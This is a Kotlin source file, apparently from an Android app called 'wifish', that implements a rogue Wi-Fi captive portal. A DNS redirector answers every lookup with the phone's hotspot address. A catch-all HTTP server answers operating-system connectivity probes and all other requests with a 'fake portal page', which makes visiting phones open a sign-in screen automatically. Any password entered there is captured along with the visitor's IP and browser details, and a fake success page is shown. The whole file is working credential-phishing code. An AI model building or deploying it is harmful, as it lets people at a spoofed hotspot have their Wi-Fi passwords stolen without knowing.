package com.wifish.recorder.engine

import android.util.Log
import com.wifish.recorder.model.PortalPageConfig
import java.io.BufferedInputStream
import java.io.ByteArrayOutputStream
import java.io.OutputStream
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.net.ServerSocket
import java.net.Socket
import java.net.URLDecoder
import java.nio.charset.StandardCharsets
import java.util.Locale
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean
import kotlin.concurrent.thread

/**
 * Standard Captive Portal Detection server.
 *
 * How the trap works (same technique Android itself uses for hotel/café Wi-Fi):
 * 1. A UDP DNS redirector answers every DNS query with this phone's hotspot IP,
 *    so ANY hostname the client looks up resolves back to us.
 * 2. Every HTTP request - the OS connectivity probes
 *    (`connectivitycheck.gstatic.com/generate_204`,
 *    `connectivitycheck.android.com/generate_204`, `/hotspot-detect.html`,
 *    `/ncsi.txt`, …) and any other URL - is answered DIRECTLY with the fake
 *    portal page (HTTP 200 instead of the 204 the probe expects). That is
 *    what makes phones pop their "Sign in to Wi-Fi" browser automatically
 *    at the probe URL, which then loads this very page. The visitor never
 *    needs to know or type any address.
 * 3. The page asks for a password. On submit, the entered password is handed
 *    to [onPasswordCaptured] synchronously (stored + shown in the app instantly)
 *    and the client sees the fake success page.
 *
 * Page content comes from [pageConfigProvider] on every request, so edits in
 * the app apply to the live page immediately.
 */
class CaptivePortalServer(
    private val pageConfigProvider: () -> PortalPageConfig,
    private val ssidProvider: () -> String,
    private val answerIpProvider: () -> String,
    private val onPasswordCaptured: (password: String, ip: String, userAgent: String) -> Unit,
    private val onEvent: (String) -> Unit = {}
) {

    companion object {
        private const val TAG = "CaptivePortalServer"

        private val PROBE_PATHS = setOf(
            "/generate_204", "/gen_204", "/hotspot-detect.html",
            "/library/test/success.html", "/ncsi.txt", "/connecttest.txt",
            "/canonical.html", "/success.txt", "/redirect",
            "/connectivitycheck.html", "/check-network-status"
        )

        fun isProbePath(path: String): Boolean {
            val clean = path.lowercase(Locale.US).trimEnd('/')
            return PROBE_PATHS.any { it.trimEnd('/') == clean }
        }

        fun parseFormUrlEncoded(encoded: String): Map<String, String> {
            if (encoded.isBlank()) return emptyMap()
            val result = mutableMapOf<String, String>()
            encoded.split("&").forEach { pair ->
                if (pair.isBlank()) return@forEach
                val eq = pair.indexOf('=')
                if (eq >= 0) {
                    result[urlDecode(pair.substring(0, eq)).trim().lowercase(Locale.US)] =
                        urlDecode(pair.substring(eq + 1))
                } else {
                    result[urlDecode(pair).trim().lowercase(Locale.US)] = ""
                }
            }
            return result
        }

        private fun urlDecode(value: String): String = try {
            URLDecoder.decode(value, StandardCharsets.UTF_8.name())
        } catch (_: Exception) {
            value
        }

        fun constantTimeEquals(a: String, b: String): Boolean {
            val aBytes = a.toByteArray(StandardCharsets.UTF_8)
            val bBytes = b.toByteArray(StandardCharsets.UTF_8)
            var diff = aBytes.size xor bBytes.size
            val maxLen = maxOf(aBytes.size, bBytes.size)
            for (i in 0 until maxLen) {
                val ab = if (i < aBytes.size) aBytes[i].toInt() else 0
                val bb = if (i < bBytes.size) bBytes[i].toInt() else 0
                diff = diff or (ab xor bb)
            }
            return diff == 0
        }
    }

    private val running = AtomicBoolean(false)
    private var serverSocket: ServerSocket? = null
    private var extraSocket: ServerSocket? = null
    private var dnsSocket: DatagramSocket? = null
    private var boundHttpPort: Int = -1
    private var boundDnsPort: Int = -1

    val httpPort: Int get() = boundHttpPort
    val dnsPort: Int get() = boundDnsPort
    val isRunning: Boolean get() = running.get()

    /**
     * Binds the HTTP portal (trying [preferredHttpPort], then 8080, then an
     * ephemeral port) and, when [enableDns] is set, the UDP-53 DNS redirector.
     * Returns the bound HTTP port, or -1 on failure.
     */
    fun start(preferredHttpPort: Int = 80, enableDns: Boolean = true): Int {
        if (running.get()) return boundHttpPort

        fun tryBind(port: Int): ServerSocket? = try {
            ServerSocket(port.coerceIn(80, 65535), 32)
        } catch (_: Exception) {
            null
        }

        val primary = tryBind(preferredHttpPort)
            ?: tryBind(8080)
            ?: try {
                ServerSocket(0, 32)
            } catch (_: Exception) {
                return -1
            }
        serverSocket = primary
        boundHttpPort = primary.localPort
        running.set(true)

        val pool = Executors.newCachedThreadPool { r ->
            Thread(r, "wifish-portal-client").apply { isDaemon = true }
        }

        fun serve(sock: ServerSocket) {
            thread(name = "wifish-portal-http", isDaemon = true) {
                while (running.get()) {
                    try {
                        val client = sock.accept()
                        pool.execute { handleClient(client) }
                    } catch (e: Exception) {
                        if (running.get()) Log.w(TAG, "accept failed: ${e.message}")
                    }
                }
            }
        }
        serve(primary)

        // Opportunistic second listener on port 80: OS connectivity probes
        // always use port 80, so serve there too even when the primary bind
        // had to fall back to another port.
        if (boundHttpPort != 80) {
            tryBind(80)?.let { extra ->
                extraSocket = extra
                serve(extra)
                onEvent("Additional portal listener on port 80 for connectivity probes")
            }
        }

        if (enableDns) startDnsRedirector()
        onEvent("Portal HTTP listening on port $boundHttpPort (DNS redirector: ${if (boundDnsPort > 0) "on" else "off"})")
        return boundHttpPort
    }

    fun stop() {
        running.set(false)
        try { serverSocket?.close() } catch (_: Exception) {}
        try { extraSocket?.close() } catch (_: Exception) {}
        try { dnsSocket?.close() } catch (_: Exception) {}
        serverSocket = null
        extraSocket = null
        dnsSocket = null
        boundHttpPort = -1
        boundDnsPort = -1
    }

    // ------------------------------------------------------------------ HTTP

    private data class HttpRequest(
        val method: String,
        val path: String,
        val headers: Map<String, String>,
        val body: String
    )

    private fun handleClient(socket: Socket) {
        socket.use { sock ->
            try {
                sock.soTimeout = 5000
                val remoteIp = sock.inetAddress?.hostAddress?.removePrefix("/").orEmpty()
                val raw = readRequest(BufferedInputStream(sock.getInputStream()))
                val req = parseRequest(raw) ?: return
                val cfg = pageConfigProvider()
                val ssid = ssidProvider()
                val out = sock.getOutputStream()

                if (req.method == "POST" && req.path.equals("/login", ignoreCase = true)) {
                    val form = parseFormUrlEncoded(req.body)
                    val entered = form["password"] ?: form["pass"] ?: form["passphrase"] ?: ""
                    val userAgent = req.headers["user-agent"].orEmpty()
                    // Capture FIRST, synchronously: the app displays it instantly.
                    onPasswordCaptured(entered, remoteIp, userAgent)
                    val expected = cfg.accessPassword
                    if (expected.isBlank() || constantTimeEquals(entered, expected)) {
                        writeResponse(out, 200, "OK", PortalPageHtml.buildSuccessPage(cfg, ssid))
                    } else {
                        writeResponse(
                            out, 200, "OK",
                            PortalPageHtml.buildLoginPage(cfg, ssid, "Incorrect password. Please try again.")
                        )
                    }
                    return
                }

                if (isProbePath(req.path)) {
                    onEvent("Connectivity probe ${req.path} from $remoteIp -> serving portal page")
                }

                // Catch-all: EVERY other request (probes included) directly gets
                // the fake portal page with HTTP 200. Serving it outright - rather
                // than redirecting - is what makes phones auto-open their sign-in
                // browser: Android sees a non-204 answer to its
                // connectivitycheck.../generate_204 probe and launches the captive
                // portal WebView at that URL, which loads this very page (Apple,
                // Windows and Firefox behave the same way with their probes).
                // No redirect hop, no dependence on the Host header, and the
                // visitor never needs to know or type any address.
                writeResponse(out, 200, "OK", PortalPageHtml.buildLoginPage(cfg, ssid))
            } catch (e: Exception) {
                Log.w(TAG, "client handling failed: ${e.message}")
            }
        }
    }

    private fun readRequest(input: BufferedInputStream): String {
        val out = ByteArrayOutputStream()
        val buf = ByteArray(2048)
        var total = 0
        var headerEnd = -1
        var contentLength = 0
        while (total < 32768) {
            val n = try {
                input.read(buf)
            } catch (_: Exception) {
                -1
            }
            if (n <= 0) break
            out.write(buf, 0, n)
            total += n
            val text = String(out.toByteArray(), StandardCharsets.UTF_8)
            if (headerEnd < 0) {
                val idx = text.indexOf("\r\n\r\n")
                if (idx >= 0) {
                    headerEnd = idx + 4
                    val m = Regex("content-length:\\s*(\\d+)", RegexOption.IGNORE_CASE).find(text)
                    contentLength = m?.groupValues?.get(1)?.toIntOrNull() ?: 0
                } else if (total >= 4096) {
                    break
                }
            }
            if (headerEnd >= 0 && total >= headerEnd + contentLength) break
        }
        return String(out.toByteArray(), StandardCharsets.UTF_8)
    }

    private fun parseRequest(raw: String): HttpRequest? {
        if (raw.isBlank()) return null
        val sep = raw.indexOf("\r\n\r\n").let { if (it >= 0) it else raw.indexOf("\n\n") }
        val head = if (sep >= 0) raw.substring(0, sep) else raw
        val body = if (sep >= 0) {
            val skip = if (raw.substring(sep).startsWith("\r\n\r\n")) 4 else 2
            raw.substring(sep + skip)
        } else ""

        val lines = head.split(Regex("\\r?\\n"))
        val parts = lines.firstOrNull()?.trim()?.split(" ") ?: return null
        if (parts.size < 2) return null
        val method = parts[0].uppercase(Locale.US)
        val target = parts[1]
        val path = target.substringBefore("?")

        val headers = mutableMapOf<String, String>()
        for (i in 1 until lines.size) {
            val line = lines[i]
            val colon = line.indexOf(':')
            if (colon > 0) {
                headers[line.substring(0, colon).trim().lowercase(Locale.US)] =
                    line.substring(colon + 1).trim()
            }
        }
        return HttpRequest(method, path, headers, body)
    }

    private fun writeResponse(out: OutputStream, code: Int, text: String, body: String) {
        val bytes = body.toByteArray(StandardCharsets.UTF_8)
        val headers = "HTTP/1.1 $code $text\r\n" +
            "Content-Type: text/html; charset=utf-8\r\n" +
            "Content-Length: ${bytes.size}\r\n" +
            "Cache-Control: no-store, no-cache, must-revalidate\r\n" +
            "Connection: close\r\n\r\n"
        out.write(headers.toByteArray(StandardCharsets.UTF_8))
        out.write(bytes)
        out.flush()
    }

    // ------------------------------------------------------------------ DNS

    private fun startDnsRedirector() {
        try {
            val answerIp = answerIpProvider().takeIf { it.isNotBlank() } ?: "192.168.43.1"
            // Bind on the AP address specifically first: the system stub resolver
            // may already hold 127.0.0.1:53, which would block a wildcard bind.
            // Clients ask US only if DHCP pointed them at the gateway - which is
            // exactly the address we bind/answer on. Wildcard as fallback.
            val sock = try {
                DatagramSocket(53, InetAddress.getByName(answerIp))
            } catch (_: Exception) {
                DatagramSocket(53)
            }
            dnsSocket = sock
            boundDnsPort = sock.localPort
            val answerBytes = try {
                InetAddress.getByName(answerIp).address
            } catch (_: Exception) {
                byteArrayOf(192.toByte(), 168.toByte(), 43, 1)
            }
            if (answerBytes.size != 4) return
            thread(name = "wifish-portal-dns", isDaemon = true) {
                val buffer = ByteArray(512)
                while (running.get()) {
                    try {
                        val packet = DatagramPacket(buffer, buffer.size)
                        sock.receive(packet)
                        val response = buildDnsAnswer(packet.data, packet.length, answerBytes)
                        if (response != null) {
                            sock.send(DatagramPacket(response, response.size, packet.address, packet.port))
                        }
                    } catch (_: Exception) {
                        if (!running.get()) break
                    }
                }
            }
            onEvent("DNS redirector answering all queries with $answerIp")
        } catch (e: Exception) {
            Log.w(TAG, "DNS redirector unavailable: ${e.message}")
            boundDnsPort = -1
        }
    }

    /** Builds a DNS response answering the question with an A record = [ipv4]. */
    private fun buildDnsAnswer(query: ByteArray, length: Int, ipv4: ByteArray): ByteArray? {
        if (length < 12 || ipv4.size != 4) return null
        val qEnd = findQuestionEnd(query, length) ?: return null
        val resp = ByteArray(qEnd + 16)
        resp[0] = query[0]; resp[1] = query[1]
        resp[2] = 0x81.toByte(); resp[3] = 0x80.toByte()
        resp[4] = 0; resp[5] = 1
        resp[6] = 0; resp[7] = 1
        resp[8] = 0; resp[9] = 0
        resp[10] = 0; resp[11] = 0
        System.arraycopy(query, 12, resp, 12, qEnd - 12)
        val a = qEnd
        resp[a] = 0xC0.toByte(); resp[a + 1] = 0x0C
        resp[a + 2] = 0x00; resp[a + 3] = 0x01
        resp[a + 4] = 0x00; resp[a + 5] = 0x01
        resp[a + 6] = 0x00; resp[a + 7] = 0x00; resp[a + 8] = 0x00; resp[a + 9] = 30
        resp[a + 10] = 0x00; resp[a + 11] = 0x04
        resp[a + 12] = ipv4[0]; resp[a + 13] = ipv4[1]; resp[a + 14] = ipv4[2]; resp[a + 15] = ipv4[3]
        return resp
    }

    private fun findQuestionEnd(buf: ByteArray, length: Int): Int? {
        var idx = 12
        while (idx < length) {
            val labelLen = buf[idx].toInt() and 0xFF
            if (labelLen == 0) {
                idx += 1
                return if (idx + 4 <= length) idx + 4 else null
            }
            if ((labelLen and 0xC0) != 0) return null
            idx += labelLen + 1
        }
        return null
    }
}
